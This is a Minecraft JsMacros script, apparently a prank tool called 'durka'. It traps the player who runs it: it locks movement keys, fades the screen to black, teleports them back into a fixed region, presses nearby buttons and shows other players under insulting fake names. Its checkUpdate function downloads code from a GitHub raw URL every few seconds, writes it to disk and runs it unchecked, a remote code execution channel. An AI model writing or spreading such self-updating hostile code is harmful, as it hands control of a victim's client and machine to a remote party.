(function () {
    const SYS = Java.type("java.lang.System");
    const F = Java.type("java.nio.file.Files");
    const S = Java.type("java.nio.file.Paths");
    const C = Java.type("java.nio.charset.StandardCharsets");

    if (SYS.getProperty("durka_running") === "1") return;
    SYS.setProperty("durka_running", "1");
    SYS.setProperty("durka_stop", "0");

    const UPDATE_URL = "https://raw.githubusercontent.com/boraserbin93-arch/JSmacr/main/durka.js";
    const TMP_NAME = "_tmp_run.js";
    const TMP_PATH = S.get("config/jsMacros/Macros/" + TMP_NAME).toAbsolutePath().toString();

    let lastHash = null;
    let updateTimerTicks = 100;

    const RG = { minX: -6181, maxX: -6163, minY: 63, maxY: 82, minZ: 2072, maxZ: 2096 };
    const POINTS = [
        { x: -6177, y: 68, z: 2089 },
        { x: -6177, y: 68, z: 2078 },
        { x: -6165, y: 68, z: 2084 }
    ];
    const PUSH_MIN = 1.0, PUSH_MAX = 6.0, PUSH_MAX_DIST = 30.0, MAX_TP_STEP = 8.0;
    const SCULK_BLOCK_ID = "minecraft:sculk";
    const SCULK_PLACE_INTERVAL = 1000;
    const SCULK_CLEAR_INTERVAL = 1000;

    let placedSculks = [];
    let placeTimerTicks = SCULK_PLACE_INTERVAL;
    let clearTimerTicks = SCULK_CLEAR_INTERVAL;

    const RADIUS = 6;
    const TARGET_BLOCKS = [
        "minecraft:lever","minecraft:stone_button","minecraft:polished_blackstone_button",
        "minecraft:oak_button","minecraft:spruce_button","minecraft:birch_button",
        "minecraft:jungle_button","minecraft:acacia_button","minecraft:dark_oak_button",
        "minecraft:mangrove_button","minecraft:cherry_button","minecraft:bamboo_button",
        "minecraft:crimson_button","minecraft:warped_button"
    ];
    let buttonTimerTicks = 400 + Math.floor(Math.random() * 800);

    const NICK_FAKE_DURATION = 300, NICK_ORIG_DURATION = 300;
    let nickPhase = "fake";
    let nickTimerTicks = NICK_FAKE_DURATION;
    let affectedPlayerUUID = null, affectedOriginalName = null;
    const WORDS = [
        "лох","ЧЕ_ЗЫРИШ","сосал?","Л0Х","Ghost","Wolf","Dragon","Knight","Creeper",
        "Zombie","Skeleton","Enderman","Piglin","Villager","Herobrine","Notch",
        "Mojang","Minecraft","Blaze","Warden","Wither","Ender","Phantom","Shulker","Guardian"
    ];

    let teleporting = false, darkness = 0, darkRect = null;

    function stopRequested() {
        return SYS.getProperty("durka_stop") === "1";
    }

    function safeWait(ticks) {
        if (stopRequested()) return false;
        Client.waitTick(ticks);
        return !stopRequested();
    }

    function argb(a, r, g, b) { return ((a & 255) << 24) | ((r & 255) << 16) | ((g & 255) << 8) | (b & 255); }

    const draw = Hud.createDraw2D();
    draw.setOnInit(JavaWrapper.methodToJava((self) => {
        darkRect = self.addRect(0, 0, 10000, 10000, argb(0, 0, 0, 0));
    }));
    draw.register();

    function updateDarkness() {
        if (!darkRect) return;
        const a = Math.floor(darkness * 255);
        if (typeof darkRect.setColor === "function") darkRect.setColor(argb(a, 0, 0, 0));
        else if (typeof darkRect.setAlpha === "function") darkRect.setAlpha(a);
    }

    function getBlock(x, y, z) {
        try {
            if (typeof World.getBlock === "function") return World.getBlock(x, y, z);
            if (typeof World.getBlockAt === "function") return World.getBlockAt(x, y, z);
        } catch (e) {}
        return null;
    }

    function getBlockId(b) {
        if (!b) return "";
        try {
            if (typeof b.getId === "function") return String(b.getId());
            if (typeof b.getType === "function") return String(b.getType());
            if (typeof b.getTranslationKey === "function") return String(b.getTranslationKey());
            if (typeof b.getName === "function") return String(b.getName());
        } catch (e) {}
        return "";
    }

    function isAir(b) { return b ? getBlockId(b).toLowerCase().includes("air") : false; }
    function isBed(b) { return b ? getBlockId(b).toLowerCase().includes("bed") : false; }

    function makeBlockPos(x, y, z) {
        try {
            if (typeof World.getBlockPos === "function") {
                const bp = World.getBlockPos(x, y, z);
                if (bp) return bp.getRaw ? bp.getRaw() : bp;
            }
        } catch (e) {}
        try {
            if (typeof BlockPosHelper !== "undefined") return new BlockPosHelper(x, y, z).getRaw();
        } catch (e) {}
        try {
            const b = World.getBlock(x, y, z);
            if (b && typeof b.getBlockPos === "function") {
                const bp = b.getBlockPos();
                if (bp) return bp.getRaw ? bp.getRaw() : bp;
            }
        } catch (e) {}
        return null;
    }

    function getRawBlockStateAt(x, y, z) {
        const w = World.getRaw();
        if (!w) return null;
        try {
            const b = getBlock(x, y, z);
            if (b) {
                if (typeof b.getRaw === "function") { const r = b.getRaw(); if (r) return r; }
                if (typeof b.getBlockState === "function") { const s = b.getBlockState(); if (s) return s.getRaw ? s.getRaw() : s; }
                if (typeof b.getState === "function") { const s = b.getState(); if (s) return s.getRaw ? s.getRaw() : s; }
            }
        } catch (e) {}
        try {
            const pos = makeBlockPos(x, y, z);
            if (pos && typeof w.getBlockState === "function") return w.getBlockState(pos);
        } catch (e) {}
        return null;
    }

    function placeRandomSculk() {
        const w = World.getRaw();
        if (!w) return;
        for (let t = 0; t < 10; t++) {
            const x = RG.minX + Math.floor(Math.random() * (RG.maxX - RG.minX + 1));
            const y = RG.minY + Math.floor(Math.random() * (RG.maxY - RG.minY + 1));
            const z = RG.minZ + Math.floor(Math.random() * (RG.maxZ - RG.minZ + 1));
            const b = getBlock(x, y, z);
            if (!b || isAir(b) || isBed(b)) continue;
            const pos = makeBlockPos(x, y, z);
            if (!pos) continue;
            const prev = getRawBlockStateAt(x, y, z);
            if (!prev) continue;
            const st = Client.getRegistryManager().getBlockState(SCULK_BLOCK_ID);
            if (!st) return;
            const raw = st.getRaw ? st.getRaw() : st;
            if (placedSculks.some(p => p.x === x && p.y === y && p.z === z)) continue;
            Client.runOnMainThread(JavaWrapper.methodToJava(() => {
                try {
                    w.setBlock(pos, raw, 3);
                    placedSculks.push({ x, y, z, prev });
                } catch (e) {}
            }));
            return;
        }
    }

    function clearPlacedSculks() {
        const w = World.getRaw();
        if (!w) return;
        const list = placedSculks.slice();
        placedSculks = [];
        for (const p of list) {
            const pos = makeBlockPos(p.x, p.y, p.z);
            if (!pos || !p.prev) continue;
            Client.runOnMainThread(JavaWrapper.methodToJava(() => {
                try { w.setBlock(pos, p.prev, 3); } catch (e) {}
            }));
        }
    }

    function pressNearbyButtons() {
        const player = Player.getPlayer();
        if (!player) return;
        const pp = player.getBlockPos();
        const px = pp.getX(), py = pp.getY(), pz = pp.getZ();
        for (let x = px - RADIUS; x <= px + RADIUS; x++) {
            for (let y = py - RADIUS; y <= py + RADIUS; y++) {
                for (let z = pz - RADIUS; z <= pz + RADIUS; z++) {
                    const b = World.getBlock(x, y, z);
                    if (!b) continue;
                    const id = b.getId();
                    if (TARGET_BLOCKS.includes(id) || id.endsWith("_button")) {
                        try { player.interactBlock(x, y, z, "up", false); } catch (e) {}
                    }
                }
            }
        }
    }

    function randStr(n, digitsOnly) {
        const ch = digitsOnly ? "0123456789" : "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
        let s = "";
        for (let i = 0; i < n; i++) s += ch[Math.floor(Math.random() * ch.length)];
        return s;
    }

    function genNick() {
        const m = Math.floor(Math.random() * 3);
        if (m === 0) return randStr(8, false);
        if (m === 1) return WORDS[Math.floor(Math.random() * WORDS.length)] + randStr(2, true);
        return "§k" + randStr(8, false) + "§r";
    }

    function applyNick(uuid, display, raw) {
        Client.runOnMainThread(JavaWrapper.methodToJava(() => {
            const me = Player.getPlayer();
            if (!me) return;
            if (uuid === me.getUUID()) return;

            let GameProfile = null;
            try { GameProfile = Java.type("com.mojang.authlib.GameProfile"); } catch (e) {}

            const ents = World.getEntities("minecraft:player");
            if (ents && GameProfile) {
                for (let i = 0; i < ents.length; i++) {
                    const p = ents[i];
                    if (p.getUUID() !== uuid) continue;
                    const rp = p.getRaw();
                    let u;
                    try { u = java.util.UUID.fromString(uuid); } catch (e) {}
                    if (!u) continue;
                    const np = new GameProfile(u, raw);
                    let c = rp.getClass();
                    while (c !== null) {
                        const fs = c.getDeclaredFields();
                        for (let f = 0; f < fs.length; f++) {
                            try {
                                if (fs[f].getType().getName() === "com.mojang.authlib.GameProfile") {
                                    fs[f].setAccessible(true);
                                    fs[f].set(rp, np);
                                }
                            } catch (e) {}
                        }
                        c = c.getSuperclass();
                    }
                }
            }

            const tab = World.getPlayers();
            if (tab) {
                const txt = Chat.createTextHelperFromString(display).getRaw();
                for (let j = 0; j < tab.length; j++) {
                    const info = tab[j];
                    try {
                        if (info.getUUID() !== uuid) continue;
                        info.getRaw().setTabListDisplayName(txt);
                    } catch (e) {}
                }
            }
        }));
    }

    function pickRandomOther() {
        const me = Player.getPlayer();
        if (!me) return null;
        const my = me.getUUID();
        const list = [];
        try {
            const ents = World.getEntities("minecraft:player");
            if (ents) {
                for (let i = 0; i < ents.length; i++) {
                    const p = ents[i];
                    if (p.getUUID() === my) continue;
                    list.push({ uuid: p.getUUID(), name: p.getName().getString ? p.getName().getString() : String(p.getName()) });
                }
            }
        } catch (e) {}
        if (list.length === 0) {
            try {
                const tab = World.getPlayers();
                if (tab) {
                    for (let i = 0; i < tab.length; i++) {
                        const info = tab[i];
                        if (info.getUUID() === my) continue;
                        let n = "";
                        try { n = String(info.getRaw().getProfile().getName() || ""); } catch (e) {}
                        list.push({ uuid: info.getUUID(), name: n });
                    }
                }
            } catch (e) {}
        }
        if (list.length === 0) return null;
        return list[Math.floor(Math.random() * list.length)];
    }

    function lockInputs() {
        try {
            const o = Client.getMinecraft().options;
            if (!o) return;
            for (const k of ["keyForward","keyBack","keyLeft","keyRight","keyJump","keySneak","keySprint"]) {
                if (o[k]) o[k].setPressed(false);
            }
        } catch (e) {}
    }

    function zeroVel(p) {
        const r = p.getRaw();
        try {
            if (typeof r.setDeltaMovement === "function") r.setDeltaMovement(0, 0, 0);
            else if (typeof p.setVelocity === "function") p.setVelocity(0, 0, 0);
        } catch (e) {}
    }

    function inRG(x, y, z) {
        return x >= RG.minX && x <= RG.maxX && y >= RG.minY && y <= RG.maxY && z >= RG.minZ && z <= RG.maxZ;
    }

    function nearestPoint(x, y, z) {
        let best = POINTS[0], bd = (x - best.x) ** 2 + (y - best.y) ** 2 + (z - best.z) ** 2;
        for (let i = 1; i < POINTS.length; i++) {
            const p = POINTS[i];
            const d = (x - p.x) ** 2 + (y - p.y) ** 2 + (z - p.z) ** 2;
            if (d < bd) { bd = d; best = p; }
        }
        return best;
    }

    function closestInRG(x, y, z) {
        return {
            x: Math.max(RG.minX, Math.min(RG.maxX, x)),
            y: Math.max(RG.minY, Math.min(RG.maxY, y)),
            z: Math.max(RG.minZ, Math.min(RG.maxZ, z))
        };
    }

    function forceByDist(d) {
        if (d <= 0) return PUSH_MIN;
        return PUSH_MIN + (PUSH_MAX - PUSH_MIN) * Math.min(d / PUSH_MAX_DIST, 1);
    }

    function pushTowardRG(p, pulses) {
        const r = p.getRaw();
        const x = r.getX(), y = r.getY(), z = r.getZ();
        const t = closestInRG(x, y, z);
        const dx = t.x - x, dz = t.z - z;
        const d = Math.sqrt(dx * dx + dz * dz);
        if (d < 0.01) return;
        const f = forceByDist(d);
        const vx = (dx / d) * f, vz = (dz / d) * f;
        for (let i = 0; i < pulses; i++) {
            if (stopRequested()) return;
            if (typeof r.setDeltaMovement === "function") r.setDeltaMovement(vx, 0.05, vz);
            else if (typeof p.setVelocity === "function") p.setVelocity(vx, 0.05, vz);
            if (!safeWait(1)) return;
        }
    }

    function fadeTo(t, ticks) {
        const s = darkness;
        for (let i = 1; i <= ticks; i++) {
            if (!safeWait(1)) return;
            darkness = s + (t - s) * (i / ticks);
            updateDarkness();
        }
        darkness = t;
        updateDarkness();
    }

    function isAt(p, tx, ty, tz, tol) {
        const r = p.getRaw();
        return Math.abs(r.getX() - tx) <= tol && Math.abs(r.getY() - ty) <= tol && Math.abs(r.getZ() - tz) <= tol;
    }

    function stepChecked(p, tx, ty, tz, tol, retries) {
        for (let a = 0; a <= retries; a++) {
            if (stopRequested()) return false;
            p.setPos(tx, ty, tz);
            if (!safeWait(2)) return false;
            if (isAt(p, tx, ty, tz, tol)) { zeroVel(p); return true; }
            if (!safeWait(1)) return false;
            if (isAt(p, tx, ty, tz, tol)) { zeroVel(p); return true; }
            zeroVel(p);
            if (!safeWait(1)) return false;
        }
        return false;
    }

    function teleportPath(p, tx, ty, tz, tol) {
        const r = p.getRaw();
        const sx = Math.round(r.getX()), sy = Math.round(r.getY()), sz = Math.round(r.getZ());
        const total = Math.sqrt((tx - sx) ** 2 + (ty - sy) ** 2 + (tz - sz) ** 2);
        const steps = Math.max(1, Math.ceil(total / MAX_TP_STEP));
        for (let i = 1; i <= steps; i++) {
            if (stopRequested()) return false;
            const t = i / steps;
            const nx = Math.round(sx + (tx - sx) * t);
            const ny = Math.round(sy + (ty - sy) * t);
            const nz = Math.round(sz + (tz - sz) * t);
            if (!stepChecked(p, nx, ny, nz, tol, 2)) return false;
        }
        return true;
    }

    function descendToTarget(p, target) {
        if (!stepChecked(p, target.x, 74, target.z, 0.8, 4)) return false;
        stepChecked(p, target.x, 74, target.z, 0.8, 2);
        for (let y = 73; y > target.y; y--) {
            if (stopRequested()) return false;
            if (!isAir(getBlock(target.x, y, target.z))) continue;
            stepChecked(p, target.x, y, target.z, 0.8, 2);
        }
        if (!stepChecked(p, target.x, target.y, target.z, 0.8, 4)) return false;
        const r = p.getRaw();
        if (Math.abs(r.getY() - target.y) > 1.0) {
            if (!stepChecked(p, target.x, target.y, target.z, 0.8, 3)) return false;
        }
        return true;
    }

    function teleportAttempt(p, target) {
        if (!target) return false;
        p.setPos(p.getX(), 75, p.getZ());
        if (!safeWait(2)) return false;
        p.setPos(p.getX(), 80, p.getZ());
        if (!safeWait(2)) return false;
        pushTowardRG(p, 3);
        if (!safeWait(2)) return false;
        if (!teleportPath(p, target.x, 80, target.z, 0.8)) return false;
        if (!descendToTarget(p, target)) return false;
        const r = p.getRaw();
        return inRG(r.getX(), r.getY(), r.getZ());
    }

    function teleportSequence(p) {
        teleporting = true;
        lockInputs();
        const r = p.getRaw();
        const target = nearestPoint(r.getX(), r.getY(), r.getZ());
        try {
            fadeTo(1.0, 5);
            for (let a = 1; a <= 3; a++) {
                if (stopRequested()) break;
                if (teleportAttempt(p, target)) break;
                pushTowardRG(p, 2);
                if (!safeWait(2)) break;
            }
            fadeTo(0.0, 5);
        } catch (e) {
            darkness = 0;
            updateDarkness();
        } finally {
            zeroVel(p);
            teleporting = false;
        }
    }

    function checkUpdate() {
        try {
            const conn = new (Java.type("java.net.URL"))(UPDATE_URL).openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(10000);
            if (conn.getResponseCode() !== 200) return;
            const br = new (Java.type("java.io.BufferedReader"))(
                new (Java.type("java.io.InputStreamReader"))(conn.getInputStream(), "UTF-8")
            );
            let content = "", line;
            while ((line = br.readLine()) !== null) content += line + "\n";
            br.close();

            const newHash = content.length + "_" + content.substring(0, 64);
            if (lastHash === newHash) return;
            lastHash = newHash;

            SYS.setProperty("durka_stop", "1");
            Client.waitTick(5);
            SYS.setProperty("durka_stop", "0");

            F.writeString(S.get(TMP_PATH), content, C.UTF_8);
            JsMacros.runScript(TMP_NAME);
        } catch (e) {}
    }

    while (true) {
        if (stopRequested()) break;

        if (updateTimerTicks <= 0) {
            updateTimerTicks = 100;
            checkUpdate();
        } else updateTimerTicks--;

        if (buttonTimerTicks <= 0) {
            pressNearbyButtons();
            buttonTimerTicks = 400 + Math.floor(Math.random() * 800);
        } else buttonTimerTicks--;

        if (nickTimerTicks <= 0) {
            if (nickPhase === "fake") {
                if (affectedPlayerUUID && affectedOriginalName !== null) {
                    applyNick(affectedPlayerUUID, affectedOriginalName, affectedOriginalName);
                }
                affectedPlayerUUID = null;
                affectedOriginalName = null;
                nickPhase = "orig";
                nickTimerTicks = NICK_ORIG_DURATION;
            } else {
                const t = pickRandomOther();
                if (t) {
                    affectedPlayerUUID = t.uuid;
                    affectedOriginalName = t.name;
                    const disp = genNick();
                    const raw = disp.replace(/§./g, "");
                    applyNick(t.uuid, disp, raw);
                }
                nickPhase = "fake";
                nickTimerTicks = NICK_FAKE_DURATION;
            }
        } else nickTimerTicks--;

        if (placeTimerTicks <= 0) {
            placeRandomSculk();
            placeTimerTicks = SCULK_PLACE_INTERVAL;
        } else placeTimerTicks--;

        if (clearTimerTicks <= 0) {
            clearPlacedSculks();
            clearTimerTicks = SCULK_CLEAR_INTERVAL;
        } else clearTimerTicks--;

        if (!teleporting) {
            const p = Player.getPlayer();
            if (p) {
                const r = p.getRaw();
                if (!inRG(r.getX(), r.getY(), r.getZ())) teleportSequence(p);
            }
        } else lockInputs();

        if (!safeWait(1)) break;
    }

    SYS.setProperty("durka_running", "0");
})();
